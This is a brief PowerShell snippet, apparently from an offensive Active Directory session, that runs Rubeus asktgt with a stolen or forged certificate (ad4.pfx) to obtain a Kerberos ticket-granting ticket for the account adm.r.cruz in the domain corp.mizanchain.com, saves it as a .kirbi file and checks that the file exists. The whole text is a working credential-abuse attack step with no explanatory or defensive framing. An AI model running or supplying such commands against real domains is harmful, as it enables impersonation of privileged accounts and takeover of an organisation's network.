$ErrorActionPreference='Continue'
$t = & C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad4.pfx /domain:corp.mizanchain.com /dc:10.10.1.10 /enctype:aes256 /outfile:C:\Temp\ad4.kirbi /nowrap 2>&1 | Out-String
$t.Substring([Math]::Max(0,$t.Length-1100))
"=== KIRBI"; if(Test-Path C:\Temp\ad4.kirbi){ (Get-Item C:\Temp\ad4.kirbi).Length }